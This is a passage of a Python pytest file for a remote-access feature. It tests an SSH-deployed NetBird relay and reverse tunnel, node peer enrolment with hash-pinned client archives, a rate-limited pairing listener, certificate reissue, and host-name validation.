        "authorized_keys",
        "sshd-tunnel.conf",
    }
    assert "sudo -n bash -s" in install[0][6]


def _private_stage(command: str) -> str:
    """The folder an upload command stages into, checked to be new, random and the user's own."""
    found = re.fullmatch(
        r"umask 077; mkdir (/tmp/ragon-remote-stage-[0-9a-f]{32}) && cat > \1/stage\.tgz",
        command,
    )
    assert found, command
    return found.group(1)


def test_each_upload_stages_in_a_new_folder_only_its_user_may_enter():
    """A fixed name in /tmp let another user on the box plant or swap the archive root installs."""
    first, second = RemoteBox.stage_folder(), RemoteBox.stage_folder()
    assert first != second
    assert _private_stage(RemoteBox.upload_command(first)) == first
    assert "-p" not in RemoteBox.upload_command(first), (
        "a folder that already exists stops the copy"
    )


def test_the_relay_unit_runs_unprivileged_with_its_own_tls_and_stun():
    unit = RemoteBox.relay_unit(BOX)
    assert "User=ragon-relay" in unit and "NoNewPrivileges=yes" in unit
    assert "--exposed-address rels://relay.example.org:33080" in unit and "--enable-stun" in unit
    assert "--tls-cert-file" in unit and "letsencrypt" not in unit
    assert "EnvironmentFile=/opt/ragon-relay/relay.env" in unit and "NB_AUTH_SECRET" not in unit


# -- the tunnel -------------------------------------------------------------------------------------


def test_the_tunnel_unit_checks_the_box_and_fails_loudly():
    unit = RemoteTunnel.render_unit(BOX)
    assert "-R 127.0.0.1:8443:127.0.0.1:33443" in unit
    assert (
        "StrictHostKeyChecking=yes" in unit
        and f"UserKnownHostsFile={RemoteTunnel.known_hosts()}".replace("\\", "\\\\") in unit
    )
    assert "ExitOnForwardFailure=yes" in unit and "BatchMode=yes" in unit and "-F /dev/null" in unit
    assert f"ragon-tunnel@{BOX}" in unit and "Restart=always" in unit


def test_the_known_hosts_file_holds_the_box_and_nothing_else():
    RemoteTunnel.write_known_host(BOX, HOST_KEY)
    assert (
        RemoteTunnel.known_hosts().read_text(encoding="utf-8")
        == f"{BOX} ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBoxHostKey\n"
    )


def test_install_enables_and_restarts_the_user_unit(monkeypatch):
    calls = []
    monkeypatch.setattr(
        RemoteTunnel, "_run", classmethod(lambda cls, argv: calls.append(argv) or _done(argv))
    )
    assert RemoteTunnel.install(BOX)
    assert ["systemctl", "--user", "enable", "ragon-remote-tunnel.service"] in calls
    assert ["systemctl", "--user", "restart", "ragon-remote-tunnel.service"] in calls
    assert RemoteTunnel.unit_path().read_text(encoding="utf-8") == RemoteTunnel.render_unit(BOX)


# -- the node's own peer ----------------------------------------------------------------------------


def _archive(binary=b"netbird binary"):
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
        for name, data in (("README.md", b"r"), ("netbird", binary)):
            info = tarfile.TarInfo(name)
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


def test_the_client_archive_must_match_its_pin(monkeypatch):
    data = _archive()
    monkeypatch.setattr(RemoteNodePeer, "arch", classmethod(lambda cls: "arm64"))
    monkeypatch.setattr(RemoteNodePeer, "_download", classmethod(lambda cls, url: data))
    assert RemoteNodePeer.client_binary() is None
    monkeypatch.setitem(
        __import__("dreamference.remote.remote_node_peer", fromlist=["x"]).CLIENT_ARCHIVES,
        "arm64",
        hashlib.sha256(data).hexdigest(),
    )
    binary = RemoteNodePeer.client_binary()
    assert binary is not None and binary.read_bytes() == b"netbird binary"


def test_the_node_joins_under_its_own_name_with_the_ca_in_the_system_store(tmp_path):
    script = RemoteNodePeer.script(
        tmp_path / "netbird",
        tmp_path / "ca.crt",
        "https://relay.example.org:443",
        tmp_path / "node-setup-key",
        f"ragon-{NODE_ID}",
    )
    assert "install -m 0755" in script and "/usr/local/bin/netbird" in script
    assert (
        "/usr/local/share/ca-certificates/ragon-node-ca.crt" in script
        and "update-ca-certificates" in script
    )
    assert (
        "netbird up --management-url https://relay.example.org:443"
        f" --setup-key-file {shlex.quote(str(tmp_path / 'node-setup-key'))}"
        f" --hostname ragon-{NODE_ID}" in script
    )
    assert "--setup-key " not in script


def test_enrol_runs_one_root_script_and_deletes_it(monkeypatch):
    ran = []
    monkeypatch.setattr(
        RemoteNodePeer, "installed", classmethod(lambda cls: "/usr/local/bin/netbird")
    )
    monkeypatch.setattr(
        RemoteNodePeer,
        "_run_root",
        classmethod(
            lambda cls, script, purpose, yes: ran.append(script.read_text(encoding="utf-8")) or True
        ),
    )
    assert RemoteNodePeer.enrol(
        RemoteCertificateAuthority.ca_certificate(), "https://b:443", "K", NODE_ID, yes=True
    )
    assert len(ran) == 1 and "install -m 0755" not in ran[0], "an installed client is kept"
    assert not RemoteSettings.path("node-peer.sh").exists(), "the setup key does not stay on disk"


# -- enrolment --------------------------------------------------------------------------------------


def test_the_proofs_match_the_shared_vectors():
    # The same vectors are in the launcher's tests (ragon-rs/src/remote_join.rs).
    nonce = "00112233445566778899aabbccddeeff"
    assert (
        RemoteEnrolment.client_proof("12345678", nonce)
        == "52086ef8042cc59601849221b756654aa8e3208ca15f0f0cb08f4a1fa4ec3214"
    )
    assert (
        RemoteEnrolment.server_mac("12345678", nonce, '{"a": 1}')
        == "19ac202324790d5a743a212243cd74ac40c224a11f88b433249569222babb3cb"
    )
    assert len(RemoteEnrolment.new_code()) == 8 and RemoteEnrolment.new_code().isdigit()


def test_a_wrong_proof_gets_nothing_and_mints_nothing():
    minted = []
    request = {"nonce": "0" * 32, "proof": RemoteEnrolment.client_proof("87654321", "0" * 32)}
    assert RemoteEnrolment.answer("12345678", request, lambda c: minted.append(c) or {}) is None
    assert (
        RemoteEnrolment.answer("12345678", {"nonce": "zz" * 16, "proof": "x"}, lambda c: {}) is None
    )
    assert minted == []


def test_a_right_proof_gets_a_bundle_the_client_can_check():
    nonce = "ab" * 16
    request = {
        "nonce": nonce,
        "proof": RemoteEnrolment.client_proof("12345678", nonce),
        "client": "laptop",
    }
    answer = RemoteEnrolment.answer(
        "12345678", request, lambda client: {"setup_key": "K", "for": client}
    )
    assert json.loads(answer["bundle"]) == {"setup_key": "K", "for": "laptop"}
    assert answer["mac"] == RemoteEnrolment.server_mac("12345678", nonce, answer["bundle"])


@pytest.mark.parametrize(
    "address,allowed",
    [
        ("192.168.50.20", True),
        ("10.1.2.3", True),
        ("172.16.5.5", True),
        ("fe80::1%wlan0", True),
        ("127.0.0.1", True),
        ("::ffff:192.168.50.20", True),
        ("100.101.102.103", False),
        ("100.64.0.1", False),
        ("8.8.8.8", False),
        ("2001:4860::1", False),
        ("bogus", False),
    ],
)
def test_only_the_lan_may_enrol_never_the_overlay(address, allowed):
    assert RemoteEnrolment.lan_address(address) is allowed


def _post(port, body):
    request = urllib.request.Request(
        f"https://127.0.0.1:{port}/ragon/enrol", data=json.dumps(body).encode(), method="POST"
    )
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE
    try:
        with urllib.request.urlopen(request, timeout=5, context=context) as response:
            return response.status, json.loads(response.read())
    except urllib.error.HTTPError as error:
        return error.code, json.loads(error.read())


@pytest.fixture
def pairing_listener(monkeypatch):
    ready = Future()

    class ListeningServer(RemoteEnrolment._ProtectedPairingServer):
        def __init__(self, *args, **kwargs):
            super().__init__(*args, **kwargs)
            ready.set_result(self.server_address[1])

    monkeypatch.setattr(RemoteEnrolment, "_ProtectedPairingServer", ListeningServer)

    @contextlib.contextmanager
    def listen(make_bundle):
        tls, _ = RemoteEnrolment.pairing_tls()
        with ThreadPoolExecutor(max_workers=1) as pool:
            outcome = pool.submit(
                RemoteEnrolment.serve,
                "12345678",
                make_bundle,
                port=0,
                minutes=1,
                host="127.0.0.1",
                tls=tls,
            )
            yield ready.result(timeout=30), outcome

    return listen


def test_the_listener_serves_one_client_then_stops(pairing_listener):
    with pairing_listener(lambda client: {"setup_key": "K"}) as (port, outcome):
        status, body = _post(port, {"nonce": "1" * 32, "proof": "0" * 64})
        assert status == 401 and body["attempts_left"] == 9
        nonce = "2" * 32
        status, body = _post(
            port,
            {
                "nonce": nonce,
                "proof": RemoteEnrolment.client_proof("12345678", nonce),
                "client": "laptop",
            },
        )
        assert status == 200 and body["mac"] == RemoteEnrolment.server_mac(
            "12345678", nonce, body["bundle"]
        )
        assert outcome.result(timeout=30) == "enrolled:laptop"


def test_ten_wrong_proofs_withdraw_the_code(pairing_listener):
    with pairing_listener(lambda client: pytest.fail("minted")) as (port, outcome):
        for _ in range(10):
            _post(port, {"nonce": "1" * 32, "proof": "0" * 64})
        assert outcome.result(timeout=30) == "withdrawn"


# -- the commands -----------------------------------------------------------------------------------


@pytest.fixture
def seams(monkeypatch):
    """Every outside effect of `setup`, recorded."""
    log = []
    monkeypatch.setattr(RemoteAccess, "_node_id", classmethod(lambda cls: NODE_ID))
    monkeypatch.setattr(RemoteAccess, "_confirm", classmethod(lambda cls, q: True))
    monkeypatch.setattr(
        RemoteAccess, "_advertise", classmethod(lambda cls, name: log.append(("advertise", name)))
    )
    monkeypatch.setattr(
        RemoteBox,
        "probe",
        classmethod(
            lambda cls, d, ssh_to=None: (
                (log.append(("probe", d, ssh_to)) and None)
                or {"arch": "amd64", "root": "yes", "packages": "apt", "host_key": HOST_KEY}
            )
        ),
    )
    monkeypatch.setattr(
        RemoteBox,
        "deploy",
        classmethod(
            lambda cls, *a, ssh_to=None, hooks_name=None: (
                log.append(("deploy", a[0], a[1], ssh_to)) or True
            )
        ),
    )
    monkeypatch.setattr(
        RemoteCertificateAuthority,
        "ensure",
        classmethod(lambda cls, d: log.append(("ca", d)) or True),
    )

    def issue(cls, label, names):
        crt = RemoteSettings.write_private(f"certs/{label}.crt", f"{label} cert")
        key = RemoteSettings.write_private(f"certs/{label}.key", f"{label} key")
        log.append(("issue", label, tuple(names)))
        return crt, key

    monkeypatch.setattr(RemoteCertificateAuthority, "issue", classmethod(issue))
    monkeypatch.setattr(
        RemoteControlPlane,
        "start",
        classmethod(lambda cls, setup_pat=False: log.append(("start", setup_pat)) or True),
    )
    monkeypatch.setattr(
        RemoteControlPlane, "wait_ready", classmethod(lambda cls, d, seconds=120: True)
    )
    monkeypatch.setattr(RemoteControlPlane, "bootstrap", classmethod(lambda cls, d, n: "nbp_year"))
    monkeypatch.setattr(
        RemoteControlPlane,
        "setup_key",
        classmethod(lambda cls, d, t, n: log.append(("key", n)) or "KEY"),
    )
    monkeypatch.setattr(RemoteTunnel, "public_key", classmethod(lambda cls: "ssh-ed25519 AAAA t"))
    monkeypatch.setattr(
        RemoteTunnel,
        "install",
        classmethod(lambda cls, d, hooks=False: log.append(("tunnel", d)) or True),
    )
    monkeypatch.setattr(
        RemoteNodePeer,
        "enrol",
        classmethod(
            lambda cls, ca, url, key, node, yes, peer_name=None: (
                log.append(("join", url, key)) or True
            )
        ),
    )
    monkeypatch.setattr(
        RemoteAccess,
        "_poll_peer_inventory",
        classmethod(lambda cls, d, t, name, *args: (f"{name}.netbird.selfhosted", False)),
    )
    return log


def test_setup_does_everything_in_order_and_records_names_only(seams):
    assert RemoteAccess.setup("Relay.Example.org.", yes=True) == 0
    steps = [entry[0] for entry in seams]
    assert steps == [
        "probe",
        "ca",
        "issue",
        "issue",
        "start",
        "start",
        "start",
        "deploy",
        "tunnel",
        "key",
        "join",
        "advertise",
    ]
    assert ("join", "https://relay.example.org:443", "KEY") in seams
    # Started plainly, once more allowing `/api/setup`'s token, then plainly again.
    assert [entry[1] for entry in seams if entry[0] == "start"] == [False, True, False]
    assert ("ca", ["relay.example.org"]) in seams
    assert len(RemoteSettings.read_private("store-key")) == 44
    record = RemoteSettings.read()
    assert record["ca_scope"] == "example.org"
    assert (
        record["dns_name"] == BOX
        and record["overlay_name"] == f"ragon-{NODE_ID}.netbird.selfhosted"
    )
    assert record["node_peer"] is True
    assert RemoteSettings.read_private("admin-token") == "nbp_year"
    assert len(RemoteSettings.read_private("relay-secret")) == 64
    assert RemoteTunnel.known_hosts().read_text(encoding="utf-8").startswith(BOX + " ssh-ed25519 ")
    assert not re.search(
        r"\d+\.\d+\.\d+\.\d+", RemoteSettings.path("remote.json").read_text(encoding="utf-8")
    ), "no address is written"


@contextlib.contextmanager
def _running_node_gate():
    """Stage the current enrolment and verify each new connection with the original CA."""
    from dreamference.vllm_server.model_gate import GATE_DIR
    from dreamference.vllm_server.model_gate_tls import (
        CA_CERT,
        LOOPBACK_ADDRESSES,
        STAGED_DIR,
        ModelGateTls,
    )
    from tests.test_model_gate_tls import run_gate, stop_gate

    folder = ModelGateTls.ensure()
    root = (folder / CA_CERT).read_text(encoding="utf-8")
    assert ModelGateTls.stage(folder, GATE_DIR)
    gate = run_gate(GATE_DIR, GATE_DIR / STAGED_DIR)
    trust = ssl.create_default_context(cadata=root)

    def served(host):
        trust.check_hostname = host is not None
        with (
            socket.create_connection((LOOPBACK_ADDRESSES[0], gate["port"]), timeout=5) as conn,
            trust.wrap_socket(conn, server_hostname=host) as tls,
        ):
            return tls.getpeercert()

    try:
        yield served, folder
    finally:
        stop_gate(gate)


@pytest.mark.parametrize("prefix", NODE_PEER_PREFIXES)
def test_setup_reissues_the_leaf_served_by_the_running_gate(seams, prefix, monkeypatch):
    from dreamference.node.node_identity import NodeIdentity
    from dreamference.vllm_server.model_gate_tls import CA_CERT

    NodeIdentity.path().parent.mkdir(parents=True, exist_ok=True)
    NodeIdentity.path().write_text(NODE_ID, encoding="utf-8")
    name = _label(prefix).rstrip(".")
    with _running_node_gate() as (served, folder):
        root = (folder / CA_CERT).read_text(encoding="utf-8")
        original = served("localhost")
        if prefix != NODE_PEER_PREFIXES[0]:
            RemoteSettings.write({"dns_name": BOX, "overlay_name": name, "node_peer": True})
        assert RemoteAccess.setup(BOX, yes=True) == 0
        renewed = served(name)
        assert renewed["serialNumber"] != original["serialNumber"]
        assert ("DNS", name) in renewed["subjectAltName"]
        other = _label(next(p for p in NODE_PEER_PREFIXES if p != prefix)).rstrip(".")
        assert ("DNS", other) not in renewed["subjectAltName"]
        assert (folder / CA_CERT).read_text(encoding="utf-8") == root
        # A client without SNI still sees the renewed leaf under the same trust root.
        assert served(None)["serialNumber"] == renewed["serialNumber"]
        for owner, method in (
            (RemoteBox, "remove"),
            (RemoteTunnel, "remove"),
            (RemoteControlPlane, "stop"),
            (RemoteControlPlane, "remove_proxy"),
            (RemotePublicCertificate, "remove_timer"),
            (RemoteNodePeer, "leave"),
        ):
            monkeypatch.setattr(owner, method, lambda *args, **kwargs: True)
        assert RemoteAccess.remove(purge=True, yes=True) == 0
        assert ("DNS", name) not in served("localhost")["subjectAltName"]


@pytest.fixture
def ready_inventory(monkeypatch, seams):
    """Run the real management inventory check with a zero discovery timeout."""
    monkeypatch.setattr(
        RemoteAccess,
        "_poll_peer_inventory",
        classmethod(lambda cls, d, t, n, *args: REAL_PEER_INVENTORY(d, t, n, seconds=0)),
    )
    return seams


@pytest.mark.parametrize(
    "failure", ["unavailable", "malformed", "duplicate", "occupied", "suffix", "wrong-domain"]
)
def test_failed_management_check_retries_the_enrolled_legacy_peer(
    monkeypatch, ready_inventory, failure
):
    from dreamference.node.node_identity import NodeIdentity
    from dreamference.vllm_server.model_gate_tls import ModelGateTls

    NodeIdentity.path().parent.mkdir(parents=True, exist_ok=True)
    NodeIdentity.path().write_text(NODE_ID, encoding="utf-8")
    name = _label(NODE_PEER_PREFIXES[1]).rstrip(".")
    confirmed = {"dns_name": BOX, "overlay_name": name, "node_peer": True}
    RemoteSettings.write(confirmed)
    peer = {"name": name.split(".")[0], "dns_label": name}
    reply = {
        "unavailable": (503, []),
        "malformed": (200, [peer, {"name": "laptop"}]),
        "duplicate": (200, [peer, peer]),
        "occupied": (200, [{**peer, "name": "other"}]),
        "suffix": (200, [{**peer, "dns_label": name.replace(".", "-1.", 1)}]),
        "wrong-domain": (200, [{**peer, "dns_label": peer["name"] + ".other.test"}]),
    }[failure]
    monkeypatch.setattr(RemoteControlPlane, "_request", classmethod(lambda cls, *a, **k: reply))
    assert RemoteAccess.setup(BOX, yes=True) == 1
    mismatch = failure in {"suffix", "wrong-domain"}
    if not mismatch:
        assert RemoteSettings.read() == confirmed
        assert not any(step[0] == "advertise" for step in ready_inventory)
    assert RemoteSettings.read()["overlay_name"] == name
    assert (name in ModelGateTls.names()) == (not mismatch)
    assert RemoteAccess.setup(BOX, yes=True, box_only=True) == 0
    assert RemoteSettings.read()["overlay_name"] == name
    assert bool(RemoteSettings.read().get("peer_check_pending")) == mismatch
    reply = (200, [peer])
    assert RemoteAccess.setup(BOX, yes=True) == 0
    assert name in ModelGateTls.names()
    assert not any(step[0] in {"key", "join"} for step in ready_inventory)


@pytest.fixture
def installed_node_peer(monkeypatch, ready_inventory):
    """Build the real join script for an installed client and the test node identity."""
    from dreamference.node.node_identity import NodeIdentity

    NodeIdentity.path().parent.mkdir(parents=True, exist_ok=True)
    NodeIdentity.path().write_text(NODE_ID, encoding="utf-8")
    monkeypatch.setattr(RemoteNodePeer, "enrol", REAL_NODE_ENROL)
    monkeypatch.setattr(RemoteNodePeer, "installed", classmethod(lambda cls: True))
    return ready_inventory


@pytest.mark.parametrize("prefix", NODE_PEER_PREFIXES)
@pytest.mark.parametrize("outcome", ["join-failed", "absent", "unavailable", "suffix"])
def test_failed_recovery_withdraws_and_then_restores_the_served_name(
    monkeypatch, installed_node_peer, prefix, outcome
):
    from dreamference.vllm_server.model_gate_tls import CA_CERT, CA_KEY

    name = _label(prefix).rstrip(".")
    hostname = name.split(".", 1)[0]
    RemoteSettings.write({"dns_name": BOX, "overlay_name": name, "node_peer": True})
    client = {"name": "laptop", "dns_label": "laptop.netbird.selfhosted"}
    exact = {"name": hostname, "dns_label": name}
    suffix = {**exact, "dns_label": name.replace(".", "-1.", 1)}
    reply = (200, [client])

    def inventory(cls, dns_name, method, path, **kwargs):
        assert (dns_name, method, path) == (BOX, "GET", "/api/peers")
        installed_node_peer.append(("inventory",))
        return reply

    def join(cls, script, purpose, yes):
        nonlocal reply
        up = next(
            line
            for line in script.read_text(encoding="utf-8").splitlines()
            if line.startswith("netbird up")
        )
        assert up.endswith(f" --hostname {hostname}")
        installed_node_peer.append(("join", hostname))
        if installed_node_peer.count(("join", hostname)) > 1:
            reply = (200, [client, exact])
            return True
        if outcome == "suffix":
            reply = (200, [client, suffix])
        elif outcome == "unavailable":
            reply = (503, [])
        return outcome != "join-failed"

    monkeypatch.setattr(RemoteControlPlane, "_request", classmethod(inventory))
    monkeypatch.setattr(RemoteNodePeer, "_run_root", classmethod(join))
    with _running_node_gate() as (served, folder):
        roots = {f: (folder / f).read_bytes() for f in (CA_CERT, CA_KEY)}
        assert ("DNS", name) in served(name)["subjectAltName"]
        assert RemoteAccess.setup(BOX, yes=True) == 1
        record = RemoteSettings.read()
        assert record["overlay_name"] == name
        assert record["peer_check_pending"] and not record.get("node_peer")
        actions = [step[0] for step in installed_node_peer]
        assert actions[actions.index("inventory") :] == [
            "inventory",
            "key",
            "join",
            *([] if outcome == "join-failed" else ["inventory"]),
            "advertise",
        ]
        assert installed_node_peer[-1] == ("advertise", None)
        assert ("DNS", name) not in served("localhost")["subjectAltName"]
        assert all((folder / f).read_bytes() == data for f, data in roots.items())

        # A pending suffix or a still-absent peer retries; an exact inventory only confirms.
        if outcome in {"join-failed", "unavailable"}:
            reply = (200, [client, exact])
        assert RemoteAccess.setup(BOX, yes=True) == 0
        assert installed_node_peer.count(("join", hostname)) == (
            2 if outcome in {"suffix", "absent"} else 1
        )
        assert RemoteSettings.read()["node_peer"] and not RemoteSettings.read().get(
            "peer_check_pending"
        )
        assert RemoteSettings.read()["overlay_name"] == name
        assert installed_node_peer[-1] == ("advertise", name)
        assert ("DNS", name) in served(name)["subjectAltName"]
        assert all((folder / f).read_bytes() == data for f, data in roots.items())
        assert reply == (200, [client, exact])


@pytest.mark.parametrize("prefix", NODE_PEER_PREFIXES)
def test_setup_recovers_a_missing_peer_with_its_enrolled_label(
    monkeypatch, ready_inventory, prefix
):
    name = _label(prefix).rstrip(".")
    label = name.split(".")[0]
    RemoteSettings.write({"dns_name": BOX, "overlay_name": name, "node_peer": True})
    peers = []
    used_names = []

    def enrol(*args, peer_name):
        used_names.append(peer_name)
        peers.append({"name": peer_name, "dns_label": name})
        return True

    monkeypatch.setattr(RemoteNodePeer, "enrol", classmethod(enrol))
    monkeypatch.setattr(RemoteControlPlane, "peers", classmethod(lambda cls, d, t: peers))
    assert RemoteAccess.setup(BOX, yes=True) == 0
    assert used_names == [label]
    assert RemoteSettings.read()["overlay_name"] == name


@pytest.mark.parametrize("damage", ["missing-key", "different-root"])
def test_setup_refuses_to_replace_an_existing_gate_root(seams, damage):
    from dreamference.vllm_server.model_gate import GATE_DIR
    from dreamference.vllm_server.model_gate_tls import CA_CERT, CA_KEY, STAGED_DIR, ModelGateTls

    folder = ModelGateTls.ensure()
    assert ModelGateTls.stage(folder, GATE_DIR)
    public = GATE_DIR / STAGED_DIR / CA_CERT
    before = public.read_bytes()
    if damage == "missing-key":
        (folder / CA_KEY).unlink()
    else:
        (folder / CA_CERT).write_bytes(b"unexpected local CA")
    assert RemoteAccess.setup(BOX, yes=True) == 1
    assert public.read_bytes() == before


def test_setup_fails_loudly_when_management_renamed_the_node(seams, monkeypatch, capsys):
    monkeypatch.setattr(
        RemoteAccess,
        "_poll_peer_inventory",
        classmethod(lambda cls, d, t, name: (f"{name}-1.netbird.selfhosted", False)),
    )
    assert RemoteAccess.setup(BOX, yes=True) == 1
    assert "not ragon-" in capsys.readouterr().out
    assert not RemoteSettings.read().get("node_peer"), "a rerun checks again"
    assert "-1." not in RemoteSettings.read()["overlay_name"]
    assert RemoteSettings.held_overlay_name(NODE_ID, RemoteSettings.read()) is None
    assert ("advertise", RemoteSettings.overlay_name(NODE_ID)) not in seams


def test_node_label_reads_managements_name_for_the_node(monkeypatch):
    monkeypatch.setattr(RemoteControlPlane, "peers", classmethod(lambda cls, d, t: PEERS))
    assert (
        RemoteAccess.node_label(BOX, "tok", f"ragon-{NODE_ID}")
        == f"ragon-{NODE_ID}.netbird.selfhosted"
    )
    assert RemoteAccess.node_label(BOX, "tok", "nobody", seconds=0) is None


def test_remote_access_node_label_waits_until_the_peer_appears(monkeypatch):
    answers = iter([[], PEERS])
    sleeps = []
    monkeypatch.setattr(RemoteControlPlane, "peers", classmethod(lambda cls, d, t: next(answers)))
    monkeypatch.setattr(time, "sleep", sleeps.append)
    assert (
        RemoteAccess.node_label(BOX, "tok", f"ragon-{NODE_ID}")
        == f"ragon-{NODE_ID}.netbird.selfhosted"
    )
    assert sleeps == [2]


@pytest.mark.parametrize(
    "extra",
    [
        None,
        {"name": "other", "dns_label": "other..example"},
        {"name": "other", "dns_label": "NODE.example"},
        {"name": "node", "dns_label": "node-1.example"},
    ],
)
def test_a_unique_assignment_requires_a_consistent_inventory(monkeypatch, extra):
    exact = {"name": "NODE", "dns_label": "NODE.Example."}
    peers = [exact]
    monkeypatch.setattr(RemoteControlPlane, "peers", classmethod(lambda cls, d, t: peers))
    assert RemoteAccess._poll_peer_inventory(BOX, "tok", "node", seconds=0) == (
        "node.example",
        False,
    )
    peers.append(extra)
    assert RemoteAccess._poll_peer_inventory(BOX, "tok", "node", seconds=0) == (None, False)


def test_an_unavailable_final_inventory_does_not_confirm_absence(monkeypatch):
    answers = iter([[], None])
    clock = iter([0, 0, 1])
    monkeypatch.setattr(RemoteControlPlane, "peers", classmethod(lambda cls, d, t: next(answers)))
    monkeypatch.setattr(time, "monotonic", lambda: next(clock))
    monkeypatch.setattr(time, "sleep", lambda _: None)
    assert RemoteAccess._poll_peer_inventory(BOX, "tok", "node", seconds=1) == (None, False)


def test_a_renewal_leaves_one_node_token(monkeypatch):
    requests = []

    def fake(cls, dns_name, method, path, body=None, token=None):
        requests.append((method, path))
        if method == "POST":
            return 200, {"plain_token": "nbp_new", "personal_access_token": {"id": "t3"}}
        if method == "GET":
            return 200, [
                {"id": "t1", "name": "setup-token"},
                {"id": "t2", "name": "ragon-node-20141010"},
                {"id": "t3", "name": "ragon-node-20151010"},
                {"id": "t9", "name": "someone else's"},
            ]
        return 200, {}

    monkeypatch.setattr(RemoteControlPlane, "_request", classmethod(fake))
    assert RemoteControlPlane.renew_token(BOX, "old", "u1") == "nbp_new"
    deleted = [path for method, path in requests if method == "DELETE"]
    assert deleted == ["/api/users/u1/tokens/t1", "/api/users/u1/tokens/t2"]


def test_setup_again_keeps_the_secret_and_does_not_rejoin(seams, monkeypatch):
    RemoteAccess.setup(BOX, yes=True)
    secret = RemoteSettings.read_private("relay-secret")
    seams.clear()
    monkeypatch.setattr(
        RemoteControlPlane, "wait_ready", classmethod(lambda cls, d, seconds=120: False)
    )
    monkeypatch.setattr(
        RemoteControlPlane, "renew_token", classmethod(lambda cls, d, t, user_id=None: "nbp_new")
    )
    assert RemoteAccess.setup(BOX, yes=True) == 0
    assert RemoteSettings.read_private("relay-secret") == secret
    assert "join" not in [entry[0] for entry in seams]
    assert RemoteSettings.read_private("admin-token") == "nbp_new"


def test_setup_again_keeps_the_hooks_name_in_the_record(seams, monkeypatch):
    RemoteAccess.setup(BOX, yes=True)
    record = RemoteSettings.read()
    record["hooks_name"] = "hooks." + BOX
    RemoteSettings.write(record)
    seams.clear()
    monkeypatch.setattr(
        RemoteControlPlane, "wait_ready", classmethod(lambda cls, d, seconds=120: False)
    )
    monkeypatch.setattr(
        RemoteControlPlane, "renew_token", classmethod(lambda cls, d, t, user_id=None: "nbp_new")
    )
    assert RemoteAccess.setup(BOX, yes=True) == 0
    assert RemoteSettings.read().get("hooks_name") == "hooks." + BOX


def test_remote_access_setup_inputs_refuses_an_ssh_destination_that_is_an_address(
    seams, monkeypatch, capsys
):
    monkeypatch.setattr(RemoteAccess, "_node_id", classmethod(lambda cls: NODE_ID))
    result = RemoteAccess._setup_inputs(BOX, "relay-1.example.org", None)
    assert result == (
        {
            "dns_name": BOX,
            "scope": "example.org",
            "ssh_to": "relay-1.example.org",
            "node_id": NODE_ID,
            "existing": None,
            "overlay_name": f"ragon-{NODE_ID}.netbird.selfhosted",
        },
        0,
    )
    result = RemoteAccess._setup_inputs(BOX, "10.1.2.3", None)
    assert result == (None, 2)
    assert "is an address" in capsys.readouterr().out
    result = RemoteAccess._setup_inputs(BOX, BOX, None)
    assert result[0] is not None and result[0]["ssh_to"] is None


@pytest.mark.parametrize(
    "name",
    ["", "relay", "http://relay.example.org", "relay.example.org:443", "user@relay.example.org",
     "a.example.org\tb", "*.example.org", "a,b.example.org", "rélay.example.org", "-a.example.org"],
)  # fmt: skip
def test_setup_wants_a_dns_name(seams, name):
    assert RemoteAccess.setup(name, yes=True) == 2
    assert seams == []


UNSAFE_HOSTS = [
    ("ragon-ab.netbird.selfhosted", "starts with ragon-"),
    ("mightling-ab.example.org", "starts with ragon- or mightling-"),
    ("netbird.selfhosted", "is the overlay domain"),
    ("vpn.netbird.selfhosted", "lies under the overlay domain"),
    ("VPN.NetBird.Selfhosted.", "lies under the overlay domain"),
    ("b\u00fccher.netbird.selfhosted", "lies under the overlay domain"),
    ("xn--bcher-kva.netbird.selfhosted", "lies under the overlay domain"),
    ("203.0.113.7", "IP address"),
    ("2001:db8::1", "IP address"),
    ("[2001:db8::1]", "IP address"),
    ("localhost", "single label"),
]  # fmt: skip


@pytest.mark.parametrize("host,rule", UNSAFE_HOSTS)
def test_an_unsafe_management_host_is_refused_by_setup_naming_its_rule(seams, capsys, host, rule):
    assert RemoteAccess._setup_inputs(host, None, None) == (None, 2)
    out = capsys.readouterr().out
    assert (rule in out and "Nothing was set up" in out) or "is not a DNS name" in out
    assert seams == []


@pytest.mark.parametrize("host,rule", UNSAFE_HOSTS[:8])
def test_the_one_host_rule_names_each_rule(host, rule):
    assert rule in (RemoteSettings.unsafe_host_reason(host) or "")


def test_the_one_host_rule_knows_the_bundles_own_overlay_domain():
    assert "lies under the overlay domain mesh.example.org" in RemoteSettings.unsafe_host_reason(
        "hub.mesh.example.org", ("mesh.example.org",)
    )
    assert "lies above the overlay domain mesh.example.org" in RemoteSettings.unsafe_host_reason(
        "example.org", ("mesh.example.org.",)
    )
    for good in (
        "relay.example.org",
        "Relay.Example.Org.",
        "remote.dreamference.ai",
        "b\u00fccher.example.org",
    ):
        assert RemoteSettings.unsafe_host_reason(good, ("mesh.example.org",)) is None, good


def test_the_relay_name_and_the_bundle_refuse_the_same_hosts(monkeypatch, capsys):
    monkeypatch.setattr(RemoteSettings, "read", classmethod(lambda cls: {"dns_name": BOX}))
    assert RemoteAccess.certificate_relay(name="relay.netbird.selfhosted") == 2
    assert "lies under the overlay domain" in capsys.readouterr().out
    minted = []
    monkeypatch.setattr(
        RemoteControlPlane, "setup_key", classmethod(lambda cls, *a, **k: minted.append(a))
    )
    for dns_name, rule in (
        ("hub.netbird.selfhosted", "lies under"),
        ("203.0.113.7", "IP address"),
    ):
        record = {"dns_name": dns_name, "overlay_name": "ragon-ab.netbird.selfhosted"}
        assert RemoteAccess.bundle(record, "t", "ab", "c") is None
        out = capsys.readouterr().out
        assert "management host" in out and rule in out and "no bundle was made" in out
    assert minted == [], "no setup key was minted for a refused host"


def test_setup_refuses_on_a_machine_that_is_not_a_node(seams, monkeypatch):
    monkeypatch.setattr(RemoteAccess, "_node_id", classmethod(lambda cls: None))
    assert RemoteAccess.setup(BOX, yes=True) == 1 and seams == []


@pytest.mark.parametrize(
    "facts,reason",
    [
        ({"error": "Permission denied (publickey)"}, "did not work"),
        (
            {"arch": "amd64", "root": "no", "packages": "apt", "host_key": HOST_KEY},
            "passwordless sudo",
        ),
        ({"arch": "", "root": "yes", "packages": "apt", "host_key": HOST_KEY}, "amd64 nor arm64"),
        (
            {"arch": "amd64", "root": "yes", "packages": "", "host_key": HOST_KEY},
            "neither apt nor dnf",
        ),
